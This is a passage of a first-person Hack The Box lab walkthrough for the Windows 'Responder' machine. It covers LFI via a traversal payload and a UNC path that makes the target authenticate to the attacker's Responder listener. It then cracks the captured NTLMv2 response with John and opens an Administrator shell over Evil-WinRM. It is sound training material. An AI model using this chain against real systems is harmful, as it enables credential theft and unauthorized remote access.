Hack The Box — Responder

Windows Penetration Testing | LFI | SMB Authentication | NTLMv2 Capture | Password Cracking | WinRM

Information| Details
Platform| Hack The Box
Machine| Responder
Target OS| Windows
Difficulty| Easy
Primary Vulnerability| Local File Inclusion (LFI)
Initial Access Vector| LFI → SMB Authentication Capture
Tools| Nmap, Responder, John the Ripper, Evil-WinRM

---

1. Introduction

Responder is a Windows-based Hack The Box machine that demonstrates how a Local File Inclusion (LFI) vulnerability in a web application can be leveraged to trigger outbound SMB authentication and capture NTLMv2 challenge-response material.

The objective was to enumerate the target, identify and exploit the file inclusion vulnerability, capture authentication material using Responder, recover the associated password through offline dictionary cracking with John the Ripper, and establish remote access to the Windows machine using Evil-WinRM.

What makes this machine interesting is how different security concepts come together to form a complete attack chain.

Rather than exploiting a single vulnerability to obtain immediate access, the process involved identifying a weakness in a web application, understanding how Windows handles network authentication, capturing authentication material, recovering credentials, and using an available remote management service to gain access.

---

2. Initial Reconnaissance — Nmap

Objective

Identify the target's exposed ports, running services, and potential entry points before interacting with the machine.

Action

I started by performing a network scan against the target IP address.

sudo nmap -T4 -A -p- <TARGET-IP>

Why I performed this scan

The first step in any penetration test is understanding the target's attack surface.

Before attempting to exploit anything, I needed to know:

- Which ports were accessible?
- Which services were running?
- Was there a web application?
- Were there remote administration services that could become useful later?

I used "-p-" because I wanted to scan all TCP ports rather than relying only on Nmap's default selection of the most common 1,000 ports.

The other options provided additional information about the discovered services and the target's operating system.

Understanding the command

Option| Purpose
"sudo"| Runs Nmap with elevated privileges.
"-T4"| Uses a faster scanning timing template.
"-A"| Enables OS detection, version detection, default scripts, and traceroute.
"-p-"| Scans all TCP ports.

Results

The scan identified two important open ports:

Port| Service| Description
80/tcp| HTTP| Web application
5985/tcp| WSMan| Windows Remote Management over HTTP

Analysis and reasoning

The discovery of port 80 immediately suggested that the machine hosted a web application. This gave me an opportunity to investigate the application for possible vulnerabilities.

Port 5985 was also interesting, although I did not initially understand its significance.

At this point, I recorded it as a potentially useful service rather than ignoring it.

This became important later when I needed to establish a remote session with the Windows machine.

Screenshot 1 — Initial Nmap scan

[INSERT SCREENSHOT: Nmap scan showing ports 80 and 5985]

---

3. Web Application Enumeration

Objective

Investigate the HTTP service and identify functionality that could expose an attack surface.

Action

After identifying port 80, I opened the target IP address in my browser.

The website appeared to be an online shopping platform where users could browse different products.

I explored the available functionality, paying attention to how the application behaved when I interacted with its features.

During this process, I noticed a language-selection option.

When I changed the language, the URL changed to something similar to:

http://<TARGET-IP>/index.php?page=French.html

Why this observation mattered

I was interested in the "page" parameter because its value changed when I selected a different language.

This suggested that the application might be using user-supplied input to determine which page or language file should be loaded.

In a poorly implemented application, this type of functionality can introduce Local File Inclusion vulnerabilities.

For example, if the application directly uses the supplied parameter to include a file without properly validating the input, an attacker may be able to supply a filesystem path instead of an expected language filename.

I did not assume that the parameter was vulnerable simply because it was named "page".

Instead, I treated it as a potential attack surface that required testing.

Connection to the next step

Having identified a parameter that appeared to control file loading, my next objective was to determine whether I could make the application access a file outside its intended directory.

This led me to test for Local File Inclusion.

Screenshot 2 — Web application and language selector

[INSERT SCREENSHOT: Shopping website showing the language-selection feature]

Screenshot 3 — URL parameter observation

[INSERT SCREENSHOT: Browser address bar showing "page=French.html"]

---

4. Testing for Local File Inclusion (LFI)

Objective

Determine whether the application could be manipulated into reading files from the target's local filesystem.

Action

Since the target was running Windows, I selected a Windows-specific system file for testing.

I replaced the original language filename in the "page" parameter with a directory traversal payload.

../../../../../Windows/System32/Drivers/etc/hosts

The resulting URL followed this structure:

http://<TARGET-IP>/index.php?page=../../../../../Windows/System32/Drivers/etc/hosts

Why I chose this file

The Windows hosts file was a suitable test because:

- It is a known file on Windows systems.
- It is normally readable by ordinary processes.
- Its contents are recognizable, making it easier to confirm whether the application returned the actual file.

I wanted to use a legitimate, identifiable system file rather than guessing whether an arbitrary path existed.

Understanding directory traversal

The "../" sequence instructs a filesystem path resolver to move one directory level upwards.

By repeating this sequence, I attempted to move outside the application's intended directory and reach the Windows filesystem.

The target file was:

Windows/System32/Drivers/etc/hosts

Result

The application returned the contents of the Windows hosts file directly in the browser.

This confirmed that the application was vulnerable to Local File Inclusion through the "page" parameter.

Why this result mattered

This was a significant discovery because it established that the application was not properly restricting the files that could be accessed through the parameter.

LFI can expose sensitive local resources, including application configuration files, credentials, and system information.

More importantly for this particular machine, the vulnerability provided an opportunity to make the Windows server access a remote network resource.

That was the direction I needed to investigate next.

Connection to the next step

I had confirmed that the application could access files based on a user-controlled path.

The next objective was to determine whether this behaviour could be used to trigger an outbound SMB connection.

This is where Responder became relevant.

Screenshot 4 — Successful LFI test

[INSERT SCREENSHOT: Browser displaying the contents of the Windows hosts file]

---

5. Understanding the Next Attack Stage — SMB Authentication

Objective

Understand how the confirmed LFI vulnerability could be leveraged to expose Windows authentication material.

The lab description indicated that the vulnerability could be used to collect the NTLMv2 challenge-response of the account running the web server.

This gave me a better understanding of what I needed to achieve.

I was no longer just trying to read another local file. I wanted the Windows machine to attempt authentication against a service controlled by my Kali machine.

Understanding UNC paths

Windows uses Universal Naming Convention (UNC) paths to access network resources.

A typical UNC path follows this structure:

\\SERVER\SHARE\RESOURCE

Unlike a normal local filesystem path, a UNC path identifies a resource on another machine.

This was important because I could supply a network path through the vulnerable "page" parameter.

If the application attempted to access that resource, the Windows server could initiate an SMB connection to the specified machine.

Depending on the authentication configuration, this could cause Windows to send an NTLMv2 challenge-response.

Why this matters

Windows environments commonly use NTLM-based authentication in certain network scenarios.

When a Windows machine attempts to authenticate to an SMB service, authentication material may be exchanged.

If an attacker controls the receiving service, they may be able to capture the resulting challenge-response.

This is the relationship between the LFI vulnerability and Responder.

Connection to the next step

I now understood that I needed a listener capable of receiving the SMB authentication attempt.

I selected Responder because it is designed to listen for and respond to certain network name-resolution and authentication requests.

---

6. Capturing NTLMv2 with Responder

Objective

Capture the authentication material generated when the vulnerable Windows application attempted to access a network resource.

6.1 Identifying the Kali VPN interface

Before starting Responder, I needed to identify the network interface used for my Hack The Box connection.

I ran:

ip -br addr

I identified "tun0" as the interface associated with my HTB VPN connection.

Why this mattered

Responder needs to listen on the correct network interface.

Selecting the wrong interface could mean listening on my local network adapter instead of the VPN interface through which the target communicates.

Therefore, identifying the correct interface was necessary to ensure that I could receive traffic from the lab machine.

Screenshot 5 — Network interface identification

[INSERT SCREENSHOT: Output of "ip -br addr" showing tun0 and its IP address]

6.2 Starting Responder

I launched Responder on the HTB VPN interface.

sudo responder -I tun0

Why I used Responder

Responder is a network security tool used to respond to certain local network name-resolution requests and capture authentication attempts.

For this exercise, I used it to receive the SMB authentication attempt generated by the vulnerable Windows application.

I kept the Responder terminal running while preparing the next request.

This was important because the authentication attempt needed to reach an actively listening service.

Screenshot 6 — Responder running

[INSERT SCREENSHOT: Responder running on tun0]

6.3 Triggering the SMB authentication attempt

With Responder running, I returned to the vulnerable web application.

I replaced the local file path in the "page" parameter with a UNC network path pointing to my Kali machine.

The general structure was:

\\<KALI-IP>\<RESOURCE>

I then loaded the modified URL.

Why I did this

The intention was to make the Windows server attempt to access a network resource hosted at my Kali IP address.

Since the web application was already confirmed to be vulnerable to file inclusion, I could use that functionality to make the server process the supplied network path.

If the Windows server attempted SMB authentication, Responder could receive the authentication exchange.

Result

Responder successfully captured an authentication attempt from the target.

The output revealed the following information:

- The target machine's IP address.
- The username associated with the authentication attempt.
- The authentication type.
- The captured NTLMv2 challenge-response material.

The username was:

RESPONDER\Administrator

The authentication type was:

NTLMv2-SSP

Understanding the captured output

A typical capture contains information similar to:

[SMB] NTLMv2-SSP Client   : <TARGET-IP>
[SMB] NTLMv2-SSP Username : RESPONDER\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::RESPONDER:...

The important distinction here is that I had not obtained the Administrator's plaintext password.

I had obtained a NetNTLMv2 challenge-response that could potentially be recovered through offline password cracking.

Why this result mattered

This was the point where the attack moved from exploiting a web application to obtaining authentication material associated with a Windows account.

The captured response provided the next opportunity: attempting to recover the password through dictionary-based cracking.

Connection to the next step

Since Responder had successfully captured the authentication material, I needed to locate the saved capture and provide it to a password-cracking tool.

I chose John the Ripper for this stage.

Screenshot 7 — Successful NTLMv2 capture

[INSERT SCREENSHOT: Responder output showing the target IP, Administrator username, and NTLMv2-SSP capture]

---

7. Locating the Captured Hash

Objective

Locate the authentication material saved by Responder so that it could be used for offline password cracking.

Action

Responder stores captured authentication material in its logs directory.

I navigated to:

cd /usr/share/responder/logs/

I then listed the available files:

ls -lah

I located the file containing the captured SMB NTLMv2 response.

Why this mattered

The capture displayed in the terminal was useful for confirming that the attack worked.

However, password-cracking tools require the captured material to be available in a suitable input file.

Locating the saved log allowed me to use the captured authentication material without having to repeat the network capture.

It also demonstrated the importance of understanding where security tools store their output.

Screenshot 8 — Responder logs directory

[INSERT SCREENSHOT: Terminal showing the captured NTLMv2 log file]

---

8. Password Cracking with John the Ripper

Objective

Attempt to recover the plaintext password associated with the captured NetNTLMv2 challenge-response.

Action

I used John the Ripper with the RockYou wordlist.

john --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt <CAPTURED-HASH-FILE>

Understanding the command

Argument| Purpose
"john"| Starts John the Ripper.
"--format=netntlmv2"| Specifies the captured authentication format.
"--wordlist="| Specifies the dictionary file to use.
"rockyou.txt"| Provides candidate passwords.
"<CAPTURED-HASH-FILE>"| Contains the captured authentication material.

Why I chose John the Ripper

The captured NetNTLMv2 response was not directly usable as a plaintext password.

I therefore needed a tool capable of testing candidate passwords against the captured challenge-response.

John the Ripper supports NetNTLMv2 and can perform dictionary-based password recovery.

The RockYou wordlist contains commonly used passwords, making it useful for demonstrating how weak passwords can be recovered through offline attacks.

Result

John the Ripper successfully recovered the password.

Username: Administrator

Recovered password: Redacted in this public write-up.

Why this mattered

The successful recovery demonstrated that capturing authentication material can have serious consequences when users have weak or guessable passwords.

It also showed that authentication material does not necessarily need to be cracked while connected to the target.

An attacker may be able to perform the password-guessing process offline.

Connection to the next step

After recovering the password, I had credentials that could potentially authenticate to the Windows machine.

However, I still needed to identify which remote access service I could use.

I returned to the information obtained during my initial Nmap scan.

Screenshot 9 — John the Ripper result

[INSERT SCREENSHOT: John showing successful password recovery. Redact the password before publishing.]

---

9. Revisiting Port 5985 — Understanding WSMan and WinRM

Objective

Identify an appropriate remote access method for the Windows machine using the credentials I had recovered.

Initial observation

During my initial Nmap scan, I had discovered:

5985/tcp open  wsman

At the time, I did not understand what WSMan represented or why it was important.

I initially considered whether I could use SSH to connect to the machine, but SSH had not been identified as an available service.

Instead of assuming that SSH was available, I revisited the service discovered during reconnaissance.

Research and understanding

I learned that WSMan refers to Web Services-Management, a protocol used for remote system management.

Windows Remote Management (WinRM) is Microsoft's implementation of this management functionality.

WinRM allows administrators to manage Windows systems remotely.

The standard WinRM HTTP listener commonly uses TCP port 5985.

Why this discovery mattered

This connected my initial reconnaissance to the credentials I had just recovered.

I already had:

- The target IP address.
- A valid username.
- A recovered password.
- An exposed remote management service.

The missing piece was a client that could communicate with WinRM from Kali Linux.

Connection to the next step

After researching the available options, I identified Evil-WinRM as a tool that could establish a remote PowerShell session with a Windows machine through WinRM.

This provided a practical way to use the credentials I had recovered.

---

10. Establishing Remote Access with Evil-WinRM

Objective

Authenticate to the Windows machine remotely using the recovered Administrator credentials.

Action

I used Evil-WinRM from Kali Linux.

evil-winrm -i <TARGET-IP> -u Administrator -p '<RECOVERED-PASSWORD>'

Understanding the command

Argument| Purpose
"evil-winrm"| Starts the Evil-WinRM client.
"-i"| Specifies the target IP address.
"-u"| Specifies the username.
"-p"| Specifies the password.

Why I used Evil-WinRM

Evil-WinRM is a command-line tool that provides remote interaction with Windows systems through WinRM.

Since port 5985 was exposed and I had recovered credentials, Evil-WinRM was an appropriate way to attempt remote authentication.

This was the point where the information collected during reconnaissance and exploitation came together.

Result

The authentication was successful.

I obtained a remote PowerShell session on the Windows machine.

This confirmed that the recovered credentials were valid for remote authentication through WinRM.

Screenshot 10 — Successful Evil-WinRM connection

[INSERT SCREENSHOT: Evil-WinRM session showing successful connection]

---

11. Post-Exploitation and Flag Retrieval

Objective

Verify the authenticated session and locate the flags required to complete the Hack The Box machine.

After obtaining the remote PowerShell session, I began exploring the Windows filesystem.

I used standard Windows commands to understand my current access and navigate the machine.

Commands used

Check the current user:

whoami

Display the machine hostname:

hostname

List files and directories:

dir

Read the contents of a file:

type <filename>

Why these commands mattered

After obtaining remote access, it was important to understand the context of the session.

"whoami" confirmed which account I was operating as.

"hostname" identified the machine.

"dir" helped me inspect the filesystem and locate relevant files.

"type" allowed me to read the contents of files, including the required lab flags.

Result

I successfully located and retrieved the required flags, completing the Responder machine.

Screenshot 11 — Remote session and flag retrieval

[INSERT SCREENSHOT: Successful flag retrieval. Redact any sensitive information you do not want publicly exposed.]

---

12. Complete Attack Chain

The following diagram summarizes the progres
